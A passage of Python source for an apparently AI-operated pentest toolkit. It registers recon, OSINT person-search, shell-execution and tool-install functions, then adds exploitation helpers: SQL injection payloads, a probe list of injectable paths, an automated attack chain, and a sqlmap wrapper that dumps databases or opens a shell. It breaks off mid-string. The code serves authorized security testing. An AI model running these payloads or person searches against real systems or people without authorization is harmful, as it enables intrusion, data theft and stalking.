            category=ToolCategory.RECONNAISSANCE,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Root domain to enumerate (e.g. example.com)."},
                },
                "required": ["target"],
            },
            status=subfinder_status,
            risk_level=RiskLevel.LOW,
            timeout=120,
        ),
        subfinder_executor,
    )

    # ── 12. Amass ─────────────────────────────────────────────────────────────
    amass_executor, amass_status = _pick_executor(_real_amass, _mock_amass, "amass")
    registry.register(
        ToolDefinition(
            id="amass_scan",
            name="Amass Subdomain Enumerator",
            description="Deep passive subdomain enumeration and DNS mapping.",
            category=ToolCategory.RECONNAISSANCE,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Root domain to enumerate."},
                },
                "required": ["target"],
            },
            status=amass_status,
            risk_level=RiskLevel.LOW,
            timeout=120,
        ),
        amass_executor,
    )

    # ── 13. Dirb ──────────────────────────────────────────────────────────────
    dirb_executor, dirb_status = _pick_executor(_real_dirb, _mock_dirb, "dirb")
    registry.register(
        ToolDefinition(
            id="dirb_scan",
            name="Dirb Directory Scanner",
            description="Classic wordlist-based web content discovery tool.",
            category=ToolCategory.DISCOVERY,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL to scan."},
                },
                "required": ["target"],
            },
            status=dirb_status,
            risk_level=RiskLevel.MEDIUM,
            timeout=180,
        ),
        dirb_executor,
    )

    # ── 14. Masscan ───────────────────────────────────────────────────────────
    masscan_executor, masscan_status = _pick_executor(_real_masscan, _mock_masscan, "masscan")
    registry.register(
        ToolDefinition(
            id="masscan_scan",
            name="Masscan High-Speed Port Scanner",
            description="Ultra-fast port scanner — covers entire internet-scale ranges in seconds.",
            category=ToolCategory.RECONNAISSANCE,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target IP or CIDR range."},
                    "ports": {"type": "string", "description": "Port range e.g. '1-1024' or '80,443,8080'."},
                    "rate": {"type": "string", "description": "Packet rate (default 1000)."},
                },
                "required": ["target"],
            },
            status=masscan_status,
            risk_level=RiskLevel.MEDIUM,
            timeout=180,
        ),
        masscan_executor,
    )

    # ── 15. Enum4linux ────────────────────────────────────────────────────────
    enum4linux_executor, enum4linux_status = _pick_executor(_real_enum4linux, _mock_enum4linux, "enum4linux")
    registry.register(
        ToolDefinition(
            id="enum4linux_scan",
            name="Enum4linux SMB Enumerator",
            description="Enumerates SMB shares, users, groups, password policies on Windows/Samba hosts.",
            category=ToolCategory.RECONNAISSANCE,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target Windows/Samba host IP."},
                },
                "required": ["target"],
            },
            status=enum4linux_status,
            risk_level=RiskLevel.MEDIUM,
            timeout=120,
        ),
        enum4linux_executor,
    )

    # ── 16. Fierce ────────────────────────────────────────────────────────────
    fierce_executor, fierce_status = _pick_executor(_real_fierce, _mock_fierce, "fierce")
    registry.register(
        ToolDefinition(
            id="fierce_scan",
            name="Fierce DNS Recon",
            description="DNS reconnaissance and subdomain discovery with zone transfer attempts.",
            category=ToolCategory.RECONNAISSANCE,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target domain."},
                },
                "required": ["target"],
            },
            status=fierce_status,
            risk_level=RiskLevel.LOW,
            timeout=120,
        ),
        fierce_executor,
    )

    # ── 17. DNSRecon ──────────────────────────────────────────────────────────
    dnsrecon_executor, dnsrecon_status = _pick_executor(_real_dnsrecon, _mock_dnsrecon, "dnsrecon")
    registry.register(
        ToolDefinition(
            id="dnsrecon_scan",
            name="DNSRecon DNS Reconnaissance",
            description="Comprehensive DNS record enumeration: A, AAAA, MX, NS, TXT, SOA, zone transfers.",
            category=ToolCategory.RECONNAISSANCE,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target domain."},
                    "scan_type": {
                        "type": "string",
                        "enum": ["std", "brt", "axfr", "rvl"],
                        "description": "Scan type: std=standard, brt=brute, axfr=zone transfer, rvl=reverse.",
                    },
                },
                "required": ["target"],
            },
            status=dnsrecon_status,
            risk_level=RiskLevel.LOW,
            timeout=120,
        ),
        dnsrecon_executor,
    )

    # ── 18. Curl Probe ────────────────────────────────────────────────────────
    curl_executor, curl_status = _pick_executor(_real_curl_probe, _mock_curl_probe, "curl")
    registry.register(
        ToolDefinition(
            id="curl_probe",
            name="Curl HTTP Probe",
            description="HTTP header inspection, redirect chain analysis, and banner grabbing via curl. Headers only — use fetch_webpage to read page title, text, and what a website offers.",
            category=ToolCategory.WEB_ANALYSIS,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL or host."},
                },
                "required": ["target"],
            },
            status=curl_status,
            risk_level=RiskLevel.LOW,
            timeout=30,
        ),
        curl_executor,
    )

    # ── 19. Open Terminal (AI-callable launcher) ───────────────────────────────
    registry.register(
        ToolDefinition(
            id="open_terminal",
            name="Open Terminal Window",
            description="Opens a new visible terminal window running the specified command. Use when the user wants to watch a tool run live.",
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "command": {"type": "string", "description": "Shell command to run in the new terminal window."},
                },
                "required": ["command"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=10,
        ),
        _executor_open_terminal,
    )

    # ── 20. Open Browser (AI-callable launcher) ───────────────────────────────
    registry.register(
        ToolDefinition(
            id="open_browser",
            name="Open Browser",
            description="Opens Firefox or the system default browser at a given URL. Use for viewing reports, ZAP, or scanning dashboards.",
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "url": {"type": "string", "description": "URL to open in the browser."},
                },
                "required": ["url"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=10,
        ),
        _executor_open_browser,
    )

    # ── 21. Open Tool Terminal (AI-callable launcher) ─────────────────────────
    registry.register(
        ToolDefinition(
            id="open_tool_terminal",
            name="Run Tool in Terminal",
            description="Runs a named Kali tool against a target in a new visible terminal window for real-time user monitoring.",
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "tool": {"type": "string", "description": "Tool name (nmap, metasploit, burpsuite, etc.)."},
                    "target": {"type": "string", "description": "Target host or URL."},
                },
                "required": ["tool", "target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.MEDIUM,
            timeout=10,
        ),
        _executor_open_tool_terminal,
    )

    # ── 22. Execute Local / Kali Command (AI-callable shell executor) ─────────
    registry.register(
        ToolDefinition(
            id="execute_command",
            name="Execute Local Command",
            description=(
                "Executes a local shell or Kali Linux CLI command (e.g. 'ollama list', 'ls -la', "
                "'which nmap', 'uname -a', 'searchsploit apache') and returns stdout, stderr, and exit code."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "command": {
                        "type": "string",
                        "description": "The exact shell or Kali CLI command to execute.",
                    },
                    "target": {
                        "type": "string",
                        "description": "Optional target context (defaults to localhost for local commands).",
                    },
                },
                "required": ["command"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.MEDIUM,
            timeout=120,
        ),
        _executor_execute_command,
    )

    # ── 23. OSINT Scan (username / email / domain / phone / person) ───────────
    async def _executor_osint_scan(args: dict[str, Any]) -> dict[str, Any]:
        """Run OSINT scan using WhatsMyName + OSINT-Framework + async engine."""
        try:
            from backend.services.osint.scanner import (
                username_scan, email_scan, domain_scan, phone_scan,
                person_search, detect_osint_target_type,
            )
        except ImportError as ie:
            return {"success": False, "error": f"OSINT module unavailable: {ie}"}

        target = (args.get("target") or "").strip()
        scan_type = (args.get("scan_type") or "").strip().lower()
        mode = (args.get("mode") or "quick").strip().lower()

        if not target:
            return {"success": False, "error": "Missing 'target' argument."}

        if not scan_type:
            scan_type = detect_osint_target_type(target)

        try:
            if scan_type == "username":
                report = await username_scan(target, mode=mode)
            elif scan_type == "email":
                report = await email_scan(target)
            elif scan_type == "domain":
                report = await domain_scan(target)
            elif scan_type == "phone":
                report = await phone_scan(target)
            elif scan_type == "person":
                context = args.get("context", "")
                report = await person_search(target, context=context)
            else:
                report = await username_scan(target, mode=mode)

            return {
                "success": True,
                "scan_type": report.scan_type,
                "target": report.target,
                "hits_count": len(report.hits),
                "hits": [
                    {"platform": h.platform, "url": h.url, "category": h.category, "note": h.note}
                    for h in report.hits
                ],
                "pivots": report.pivots[:15],
                "stats": report.stats,
                "elapsed": f"{report.elapsed:.1f}s",
                "markdown": report.to_markdown(),
                "framework_tools": report.framework_tools[:6],
            }
        except Exception as exc:
            logger.exception("OSINT scan error")
            return {"success": False, "error": str(exc)}

    registry.register(
        ToolDefinition(
            id="osint_scan",
            name="OSINT Scanner",
            description=(
                "Open-Source Intelligence (OSINT) scan for a username, email address, domain, "
                "phone number, or real person name. "
                "Checks 690+ platforms (WhatsMyName), certificate transparency, WHOIS/RDAP, DNS, "
                "GitHub commit exposure, Gravatar, Keybase, crt.sh subdomains, and generates "
                "investigative dorks. Use when user asks to investigate, find, search, or lookup "
                "a person, username, handle, email, phone, or domain. "
                "auto-detects target type if not specified."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {
                        "type": "string",
                        "description": "The username, email, domain, phone number, or person name to investigate.",
                    },
                    "scan_type": {
                        "type": "string",
                        "enum": ["username", "email", "domain", "phone", "person", "auto"],
                        "description": "Type of OSINT scan. Leave blank or 'auto' for automatic detection.",
                    },
                    "mode": {
                        "type": "string",
                        "enum": ["quick", "deep"],
                        "description": "'quick' scans top ~150 platforms (seconds); 'deep' scans all 690+ (1-2 min). Default: quick.",
                    },
                    "context": {
                        "type": "string",
                        "description": "Optional extra context for person search (e.g. city, company, known alias).",
                    },
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=180,
        ),
        _executor_osint_scan,
    )

    # ── 24. OSINT Framework Browser (search & recommend tools) ────────────────
    async def _executor_osint_framework(args: dict[str, Any]) -> dict[str, Any]:
        """Search the OSINT Framework catalog and return recommended tools."""
        try:
            from backend.services.osint.data_manager import search_arf, get_arf_categories
        except ImportError as ie:
            return {"success": False, "error": f"OSINT module unavailable: {ie}"}

        query = (args.get("query") or "").strip()
        category = (args.get("category") or "").strip()

        if not query and not category:
            categories = get_arf_categories()
            return {
                "success": True,
                "categories": categories,
                "message": "OSINT Framework categories. Use query + category to find specific tools.",
            }

        results = search_arf(query, category_filter=category, max_results=15)
        if not results:
            return {
                "success": True,
                "results": [],
                "message": f"No OSINT Framework tools matched '{query}' in category '{category}'.",
            }

        lines = [f"### 🔍 OSINT Framework Tools — `{query or category}`\n"]
        for t in results:
            lines.append(
                f"- **{t['name']}** [{t.get('pricing','?')}] `{t.get('category','')}`  \n"
                f"  {t.get('description','')[:150]}  \n"
                f"  Input: `{t.get('input','')}` → Output: `{t.get('output','')}` | "
                f"OPSEC: `{t.get('opsec','')}` | 🔗 {t.get('url','')}"
            )

        return {
            "success": True,
            "count": len(results),
            "results": results,
            "markdown": "\n".join(lines),
        }

    registry.register(
        ToolDefinition(
            id="osint_framework",
            name="OSINT Framework Browser",
            description=(
                "Search the OSINT Framework (osintframework.com) catalog of 500+ free OSINT tools "
                "and resources, categorised by Username, Email, Domain, IP, Phone, People Search, "
                "Social Networks, and more. Returns tool descriptions, URLs, free/paid status, "
                "OPSEC level, and best-use-case guidance. "
                "Use when user asks what OSINT tools to use, or needs tool recommendations."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "query": {
                        "type": "string",
                        "description": "Keywords to search for (e.g. 'username', 'email lookup', 'phone', 'reverse image').",
                    },
                    "category": {
                        "type": "string",
                        "description": "Filter by OSINT Framework top-level category (e.g. 'Username', 'Email', 'Domain', 'Phone', 'People', 'Social Networks').",
                    },
                },
                "required": [],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=30,
        ),
        _executor_osint_framework,
    )

    # ── Register red team exploitation tools ──────────────────────────────────
    _register_redteam_tools(registry)

    # ── CTF flag hunting (pure Python — always available, no binary needed) ────
    registry.register(
        ToolDefinition(
            id="ctf_flag_hunt",
            name="CTF Flag Hunter (local files)",
            description=(
                "Searches a file or directory on this machine for CTF flags — "
                "flag{}, picoCTF{}, HTB{}, THM{}, root{} and generic PREFIX{} — "
                "and also decodes base64, hex and ROT13 before matching. "
                "Use it for forensics, stego, source-review and log challenges. "
                "Reports only strings that actually matched; never invents a flag."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "path": {
                        "type": "string",
                        "description": "Absolute path to a file or directory to scan.",
                    },
                    "recursive": {
                        "type": "boolean",
                        "description": "Walk subdirectories (default true).",
                    },
                    "max_files": {
                        "type": "integer",
                        "description": "Stop after this many files (default and cap: 400).",
                    },
                },
                "required": ["path"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=120,
        ),
        ctf_flag_hunt_executor,
    )

    registry.register(
        ToolDefinition(
            id="ctf_web_hunt",
            name="CTF Flag Hunter (web)",
            description=(
                "Probes a web challenge for flags across the usual drop points "
                "(/flag, /flag.txt, /robots.txt, /.env, /.git/HEAD, backups, source "
                "archives), then scans pages, HTML comments and response headers. "
                "Decodes base64/hex/ROT13 before matching. Authorized targets only."
            ),
            category=ToolCategory.WEB_ANALYSIS,
            input_schema={
                "type": "object",
                "properties": {
                    "url": {
                        "type": "string",
                        "description": "Challenge URL (scheme optional).",
                    },
                    "timeout": {
                        "type": "number",
                        "description": "Per-request timeout in seconds (default 8).",
                    },
                },
                "required": ["url"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=180,
        ),
        ctf_web_hunt_executor,
    )

    registry.register(
        ToolDefinition(
            id="ctf_triage",
            name="CTF Challenge Triage & Multi-Step Planner",
            description=(
                "Performs multi-step local CTF analysis on a file or directory: identifies file "
                "type via magic bytes, computes SHA-256 and Shannon entropy, scans text/binary "
                "strings and ZIP members for flags (with chained base64/base32/hex/URL/binary/"
                "decimal/Caesar decoding), detects embedded file signatures, extracts hash/JWT "
                "clues, and returns the exact installed-vs-missing Kali tool plan (checksec, "
                "radare2, gdb, ghidra, exiftool, zsteg, steghide, binwalk, tshark, etc.)."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "path": {
                        "type": "string",
                        "description": "Local file or directory path for the CTF challenge.",
                    },
                },
                "required": ["path"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=120,
        ),
        ctf_triage_executor,
    )

    # ── Self-installation: inventory, gap analysis, tool installation ────────
    registry.register(
        ToolDefinition(
            id="tool_inventory",
            name="Installed Security Tools Inventory",
            description=(
                "Lists which security tools are really installed on this machine and which "
                "catalogued Kali tools are missing, plus the platform and available package "
                "managers. Use it before claiming a tool is available or unavailable."
            ),
            category=ToolCategory.UTILITY,
            input_schema={"type": "object", "properties": {}, "required": []},
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=60,
        ),
        _executor_tool_inventory,
    )

    registry.register(
        ToolDefinition(
            id="tool_gap_analysis",
            name="Missing Tool Analysis",
            description=(
                "Given what the user asked for, returns the tools that request needs, which "
                "of them are already installed, which are missing, and the exact install "
                "command for each missing one. Call this before a pentest so missing tools "
                "are offered instead of silently skipped."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "task": {
                        "type": "string",
                        "description": "What the user asked for, e.g. 'scan this wordpress site for XSS'.",
                    },
                },
                "required": ["task"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=60,
        ),
        _executor_tool_gap_analysis,
    )

    registry.register(
        ToolDefinition(
            id="tool_install",
            name="Install Security Tool",
            description=(
                "Installs a security tool or package on this machine with the system package "
                "manager (winget/choco/apt/dnf/pacman/apk/pip/go/gem/cargo). "
                "Call it with confirm=false first: that only returns the exact command, changes "
                "nothing, and lets you show the user what will run. Call it again with "
                "confirm=true ONLY after the user agrees to install that tool. "
                "It never runs sudo; when root is required it returns the command for the user "
                "to run. Success is reported only after the binary is found again."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "tool": {
                        "type": "string",
                        "description": "Tool or package name, e.g. nmap, nuclei, wireshark, sqlmap.",
                    },
                    "confirm": {
                        "type": "boolean",
                        "description": (
                            "false (default) = show the install plan only. true = actually "
                            "install, only after the user said yes in this conversation."
                        ),
                    },
                },
                "required": ["tool"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.HIGH,
            timeout=900,
        ),
        _executor_tool_install,
    )

    registry.register(
        ToolDefinition(
            id="discover_kali_tools",
            name="Discover All Installed Kali/System Tools",
            description=(
                "Searches ALL executables installed on this machine — both catalogued security "
                "tools and uncatalogued Kali Linux binaries on PATH / /opt / ~/go/bin — returning "
                "real paths and Debian/Kali package descriptions. Use this to find any installed "
                "tool even when it has no dedicated wrapper."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "query": {
                        "type": "string",
                        "description": "Optional keyword filter (e.g. 'smb', 'dns', 'wifi', 'forensic', 'yara'). Empty lists top installed tools.",
                    },
                    "limit": {
                        "type": "integer",
                        "description": "Max tools to return (default 50, max 200).",
                    },
                },
                "required": [],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=30,
        ),
        _executor_discover_kali_tools,
    )

    registry.register(
        ToolDefinition(
            id="tool_help",
            name="Inspect Installed Tool Help",
            description=(
                "Safely runs `<binary> --help` (or `-h`) on any installed CLI tool on PATH so you "
                "can check its real flags and usage before executing it."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "tool": {
                        "type": "string",
                        "description": "Binary name or catalog alias (e.g. 'ffuf', 'feroxbuster', 'tshark').",
                    },
                },
                "required": ["tool"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=20,
        ),
        _executor_tool_help,
    )

    registry.register(
        ToolDefinition(
            id="cve_lookup",
            name="CVE & CISA KEV Intelligence Lookup",
            description=(
                "Queries NIST NVD API v2 and cross-references the CISA Known Exploited "
                "Vulnerabilities (KEV) catalog for a fingerprinted software product and version "
                "(e.g. product='nginx', version='1.18.0'). Read-only defensive enrichment."
            ),
            category=ToolCategory.UTILITY,
            input_schema={
                "type": "object",
                "properties": {
                    "product": {
                        "type": "string",
                        "description": "Software or CMS name (e.g. 'nginx', 'apache', 'wordpress', 'openssh').",
                    },
                    "version": {
                        "type": "string",
                        "description": "Optional version string (e.g. '1.18.0', '6.4').",
                    },
                    "limit": {
                        "type": "integer",
                        "description": "Maximum CVEs to return (default 5, max 15).",
                    },
                },
                "required": ["product"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=30,
        ),
        cve_lookup_executor,
    )

    registry.register(
        ToolDefinition(
            id="auth_diff_audit",
            name="Dual-Session Access-Control Diff",
            description=(
                "Autorize-style read-only GET comparison across Account A (baseline), optional "
                "Account B (lower privilege), and unauthenticated requests to flag potential "
                "missing authentication or broken access control (IDOR) on authorized endpoints."
            ),
            category=ToolCategory.WEB_ANALYSIS,
            input_schema={
                "type": "object",
                "properties": {
                    "endpoints": {
                        "type": "array",
                        "items": {"type": "string"},
                        "description": "Authorized endpoint URLs to compare.",
                    },
                    "bearer_a": {"type": "string", "description": "Bearer token for Account A (baseline)."},
                    "bearer_b": {"type": "string", "description": "Optional Bearer token for Account B."},
                    "cookie_a": {"type": "string", "description": "Optional Cookie header for Account A."},
                    "cookie_b": {"type": "string", "description": "Optional Cookie header for Account B."},
                    "check_unauth": {"type": "boolean", "description": "Compare against unauthenticated GET (default true)."},
                },
                "required": ["endpoints"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.MEDIUM,
            timeout=120,
        ),
        auth_diff_executor,
    )

    async def _fetch_webpage_exec(args: dict[str, Any]) -> dict[str, Any]:
        from backend.services.web_content import fetch_webpage
        target = str(args.get("target") or args.get("url") or "").strip()
        max_chars = int(args.get("max_text_chars") or 4000)
        return await fetch_webpage(target, max_text_chars=max(500, min(max_chars, 12000)))

    registry.register(
        ToolDefinition(
            id="fetch_webpage",
            name="Fetch Webpage Content & Summary",
            description=(
                "Fetch a website's HTML and extract readable content: page title, meta description, "
                "headings, key navigation links, contact emails/phones, and visible body text. "
                "Use this whenever the user asks what a website is, its purpose, or what it offers."
            ),
            category=ToolCategory.WEB_ANALYSIS,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Website domain or full URL."},
                    "max_text_chars": {"type": "integer", "description": "Max visible text characters (default 4000)."},
                },
                "required": ["target"],
            },
            status=ToolStatus.AVAILABLE,
            risk_level=RiskLevel.LOW,
            timeout=25,
        ),
        _fetch_webpage_exec,
    )

    return registry
# Added for active exploitation after vulnerability discovery.
# All tools require explicit user consent (authorized targets only).
# ──────────────────────────────────────────────────────────────────────────────


# ─────────────────────────────────────────────────────────────────────────────────
# PRE-FLIGHT & EXPLOITATION HELPERS
# ─────────────────────────────────────────────────────────────────────────────────

COMMON_INJECTABLE_PATHS: list[str] = [
    "/listproducts.php?cat=1",
    "/product.php?id=1",
    "/cat.php?id=1",
    "/news.php?id=1",
    "/article.php?id=1",
    "/item.php?id=1",
    "/showimage.php?file=test",
    "/index.php?id=1",
    "/search.php?query=test",
    "/view.php?id=1",
    "/page.php?id=1",
    "/read.php?id=1",
    "/detail.php?id=1",
    "/show.php?id=1",
    "/content.php?id=1",
]


async def _check_target_reachable(url: str, timeout: float = 6.0) -> dict:
    """Quick DNS + HTTP reachability check before running expensive tools."""
    import urllib.error
    import urllib.request
    if not url.startswith("http"):
        url = f"http://{url}"
    parsed = urlparse(url)
    host = parsed.hostname or url.split("/")[0]
    try:
        socket.gethostbyname(host)
    except socket.gaierror:
        return {
            "reachable": False, "url": url,
            "error": f"DNS resolution failed: host '{host}' does not exist",
            "suggestion": (
                "Target domain does not exist. Use a known vulnerable test site:\n"
                "  testphp.vulnweb.com  — Acunetix demo (SQLi, XSS, LFI)\n"
                "  demo.testfire.net    — IBM demo bank app\n"
                "  juice-shop.herokuapp.com — OWASP Juice Shop"
            ),
        }
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0 (KaliAI Security Scanner)"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return {"reachable": True, "status_code": resp.status, "url": url}
    except urllib.error.HTTPError as e:
        return {"reachable": True, "status_code": e.code, "url": url}
    except Exception as e:
        return {
            "reachable": False, "url": url, "error": str(e),
            "suggestion": "Target may be offline or behind a firewall. Try testphp.vulnweb.com.",
        }


async def _discover_injectable_endpoint(base_url: str, timeout: float = 5.0) -> str | None:
    """Try common injectable paths on the base URL and return the first HTTP 200 URL."""
    import urllib.request
    import urllib.error
    if not base_url.startswith("http"):
        base_url = f"http://{base_url}"
    parsed = urlparse(base_url)
    root = f"{parsed.scheme}://{parsed.netloc}"
    for path in COMMON_INJECTABLE_PATHS:
        candidate = root + path
        try:
            req = urllib.request.Request(candidate, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                if resp.status == 200:
                    return candidate
        except Exception:
            continue
    return None


async def _python_sqli_test(url: str) -> dict:
    """
    Pure-Python SQL injection tester - no sqlmap needed.
    Tests boolean-blind and error-based SQLi on URL parameters.
    """
    import urllib.parse
    import urllib.request
    import urllib.error
    parsed = urlparse(url)
    if not parsed.query:
        return {"injectable": False, "url": url, "reason": "No query parameters to test"}
    params = dict(urllib.parse.parse_qsl(parsed.query))
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    BOOLEAN_PAIRS = [
        ("' OR '1'='1' --", "' OR '1'='2' --"),
        ("1 OR 1=1", "1 OR 1=2"),
        ("1' AND '1'='1", "1' AND '1'='2"),
        ("' OR 1=1--", "' OR 1=2--"),
    ]
    ERROR_PAYLOADS = ["'", "''", "1'", '1"']
    ERROR_SIGS = [
        "sql", "mysql", "syntax error", "warning:", "you have an error",
        "ora-", "pg_query", "sqlite", "odbc", "pdo", "sqlstate", "unterminated",
    ]
    confirmed, evidence = [], []

    def _fetch(test_url: str):
        try:
            req = urllib.request.Request(test_url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=8) as r:
                return r.read(8000).decode("utf-8", errors="replace"), r.status
        except urllib.error.HTTPError as e:
            return e.read(2000).decode("utf-8", errors="replace"), e.code
        except Exception as ex:
            return str(ex), 0

    for param in params:
        # 1. Error-based detection
        for ep in ERROR_PAYLOADS:
            test_params = dict(params)
            test_params[param] = ep
            test_url = base + "?" + urllib.parse.urlencode(test_params)
            body, _ = _fetch(test_url)
            bl = body.lower()
            for sig in ERROR_SIGS:
                if sig in bl:
                    confirmed.append(param)
                    evidence.append({"param": param, "payload": ep, "type": "error-based", "signature": sig, "url": test_url})
                    break
            else:
                continue
            break
        # 2. Boolean-blind detection
        if param not in confirmed:
            for tp, fp in BOOLEAN_PAIRS:
                true_p = dict(params)
                true_p[param] = tp
                false_p = dict(params)
                false_p[param] = fp
                tb, _ = _fetch(base + "?" + urllib.parse.urlencode(true_p))
                fb, _ = _fetch(base + "?" + urllib.parse.urlencode(false_p))
                if abs(len(tb) - len(fb)) > 100:
                    confirmed.append(param)
                    evidence.append({"param": param, "true_payload": tp, "false_payload": fp, "type": "boolean-blind", "true_len": len(tb), "false_len": len(fb), "url": base + "?" + urllib.parse.urlencode(true_p)})
                    break
    return {
        "injectable": bool(confirmed),
        "url": url,
        "confirmed_params": confirmed,
        "evidence": evidence,
        "total_params_tested": len(params),
    }


async def _target_check(args: dict) -> dict:
    """Pre-flight DNS + HTTP reachability check for any target."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    result = await _check_target_reachable(url)
    if result["reachable"]:
        result["message"] = f"Target {url} is ONLINE (HTTP {result.get('status_code', '?')})"
    else:
        result["message"] = f"Target {url} UNREACHABLE: {result.get('error', '')}"
    return result


async def _auto_attack(args: dict) -> dict:
    """Run the whole live attack chain against one target in a single call."""
    from backend.services.attack_pipeline import LiveAttackPipeline

    target = args.get("target", "localhost")
    deep = bool(args.get("deep", False))
    pipeline = LiveAttackPipeline(
        target,
        deep=deep,
        max_points=12 if deep else 6,
        max_pages=20 if deep else 15,
        timeout=8.0 if deep else 6.0,
    )
    result = await pipeline.run()
    counts = result.get("severity_counts") or {}
    result["summary"] = (
        f"{result.get('finding_count', 0)} confirmed finding(s) on {target} "
        f"(critical={counts.get('critical', 0)}, high={counts.get('high', 0)}, "
        f"medium={counts.get('medium', 0)}, low={counts.get('low', 0)}) "
        f"in {result.get('duration', '?')}"
    )
    return result


async def _http_sqli_test(args: dict) -> dict:
    """Pure-Python SQL injection tester - works without sqlmap installed."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    reach = await _check_target_reachable(url)
    if not reach["reachable"]:
        return {
            "tool": "http_sqli_test", "injectable": False, "url": url,
            "error": reach.get("error", "Target unreachable"),
            "suggestion": reach.get("suggestion", ""),
        }
    parsed = urlparse(url)
    if not parsed.query:
        disc = await _discover_injectable_endpoint(url)
        if disc:
            result = await _python_sqli_test(disc)
            result["tool"] = "http_sqli_test"
            result["auto_discovered_url"] = disc
            return result
        return {
            "tool": "http_sqli_test", "injectable": False, "url": url,
            "reason": "No query params in URL and no injectable endpoints discovered on common paths",
        }
    result = await _python_sqli_test(url)
    result["tool"] = "http_sqli_test"
    return result


async def _real_sqlmap_exploit(args: dict[str, Any]) -> dict[str, Any]:
    """SQLMap exploitation — dump databases, tables, data from confirmed SQLi targets."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    action = args.get("action", "dbs")   # dbs | tables | dump | shell
    db = args.get("database", "")
    table = args.get("table", "")
    flags = args.get("flags", [])
    if isinstance(flags, str):
        flags = flags.split()
    safe_flags: list[str] = []
    for tok in flags:
        t = str(tok)
        if any(c in t for c in ("\n", "\r", "\x00")) or t.startswith("--eval"):
            continue
        safe_flags.append(t)
    flags = safe_flags
    start = time.monotonic()

    # ── STEP 0: Pre-flight reachability check ──────────────────────────────────
    reach = await _check_target_reachable(url)
    if not reach["reachable"]:
        return {
            "tool": "sqlmap_exploit", "mock": False, "target": target, "action": action,
            "sqli_confirmed": False, "databases": [], "tables": [], "dumped": [],
            "error": reach.get("error", "Target unreachable"),
            "suggestion": reach.get("suggestion", ""),
            "stdout": f"Pre-flight check failed: {reach.get('error', 'unreachable')}\n{reach.get('suggestion', '')}",
            "scan_time": f"{round(time.monotonic() - start, 2)}s", "exit_code": -1,
        }

    # ── STEP 1: Auto-discover injectable endpoint if URL has no params ─────────
    parsed_url = urlparse(url)
    if not parsed_url.query and action == "dbs":
        discovered = await _discover_injectable_endpoint(url)
        if discovered:
            logger.info("sqlmap_exploit: auto-discovered injectable endpoint: %s", discovered)
            url = discovered
        else:
            # Try root URL with forms crawl anyway — sqlmap will crawl for forms
            logger.info("sqlmap_exploit: no specific endpoint found, will crawl from root: %s", url)

    # ── STEP 2: Check sqlmap binary ────────────────────────────────────────────
    if not _find_binary("sqlmap"):
        # Fallback: pure-Python SQLi test
        logger.info("sqlmap not found — falling back to pure-Python SQLi test on %s", url)
        py_result = await _python_sqli_test(url)
        py_result["tool"] = "sqlmap_exploit"
        py_result["fallback"] = "sqlmap_not_installed"
        py_result["note"] = (
            "sqlmap is not installed, so the injectable endpoint was confirmed with the "
